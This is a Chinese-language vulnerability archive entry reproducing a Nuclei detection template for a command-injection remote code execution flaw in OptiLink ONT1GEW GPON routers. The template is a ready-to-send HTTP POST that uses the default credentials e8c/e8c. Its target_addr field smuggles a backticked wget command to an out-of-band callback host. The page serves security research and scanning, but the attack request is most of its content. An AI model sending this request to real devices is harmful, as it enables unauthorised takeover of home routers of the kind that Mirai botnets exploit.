---
title: 'optilink-ont1gew-gpon-rce: OptiLink ONT1GEW GPON Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: OptiLink ONT1GEW GPON
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/optilink-ont1gew-gpon-rce.yaml
biupoc_url: https://poc.biu.life/ti/rOmZhYrAZviAgXwlASr3JCgOJsACn-18CNGEKwQeWXiZllhWgvRDrBNdSA8vOsxY5Pg6-2MXiQ9myJmyoorRYzA_45tFuYEXnGFsDcuYb_i_C5cnMZdxpN5dsw
references:
- https://nvd.nist.gov/vuln/detail/CVE-2025-34049
- https://www.exploit-db.com/exploits/49955
- https://vulncheck.com/advisories/optilink-ont1gew-router-rce
- https://packetstorm.news/files/id/162993
- https://github.com/advisories/GHSA-53rj-48p2-7m5j
- https://s4e.io/tools/optilink-ont1gew-gpon-remote-code-execution
- https://access.redhat.com/security/cve/cve-2025-34049
- https://packetstormsecurity.com/files/162993/OptiLink-ONT1GEW-GPON-2.1.11_X101-Remote-Code-Execution.html
---

# optilink-ont1gew-gpon-rce: OptiLink ONT1GEW GPON Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rOmZhYrAZviAgXwlASr3JCgOJsACn-18CNGEKwQeWXiZllhWgvRDrBNdSA8vOsxY5Pg6-2MXiQ9myJmyoorRYzA_45tFuYEXnGFsDcuYb_i_C5cnMZdxpN5dsw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OptiLink ONT1GEW GPON
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OptiLink is susceptible to remote code execution vulnerabilities which could allow an authenticated, remote attacker to perform command injection attacks against an affected device.

## PoC

```yaml
id: optilink-ont1gew-gpon-rce

info:
  name: OptiLink ONT1GEW GPON Remote Code Execution
  author: gy741
  severity: critical
  description: OptiLink is susceptible to remote code execution vulnerabilities which could allow an authenticated, remote attacker to perform command injection attacks against an affected device.
  reference:
    - https://packetstormsecurity.com/files/162993/OptiLink-ONT1GEW-GPON-2.1.11_X101-Remote-Code-Execution.html
    - https://www.fortinet.com/blog/threat-research/the-ghosts-of-mirai
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: optiLink,rce,oast,mirai,packetstorm,vuln

http:
  - raw:
      - |
        POST /boaform/admin/formTracert HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
        Content-Type: application/x-www-form-urlencoded
        Origin: {{BaseURL}}
        Referer: {{BaseURL}}/diag_ping_admin_en.asp
        User: e8c
        Password: e8c

        target_addr="1.1.1.1+`wget+http%3A%2F%2F{{interactsh-url}}%2F`"&waninf=127.0.0.1"

    matchers:
      - type: word
        part: interactsh_protocol # Confirms the HTTP Interaction
        words:
          - "http"
# digest: 4a0a004730450220685c31921ba0a77cccd3b20fd3139d17c0786d60679a99fc9176a13576cb03b5022100f59f256de5f00d7d7fb8acbeef492f3b03dab4a28a3144de1b01a5085e0b684b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_optilink-ont1gew-gpon-rce-optilink-ont1gew-gpon-remote-code-execution.yaml`](../../pocs/2025/2025_optilink-ont1gew-gpon-rce-optilink-ont1gew-gpon-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/optilink-ont1gew-gpon-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2025-34049
- https://www.exploit-db.com/exploits/49955
- https://vulncheck.com/advisories/optilink-ont1gew-router-rce
- https://packetstorm.news/files/id/162993
- https://github.com/advisories/GHSA-53rj-48p2-7m5j
- https://s4e.io/tools/optilink-ont1gew-gpon-remote-code-execution
- https://access.redhat.com/security/cve/cve-2025-34049
- https://packetstormsecurity.com/files/162993/OptiLink-ONT1GEW-GPON-2.1.11_X101-Remote-Code-Execution.html
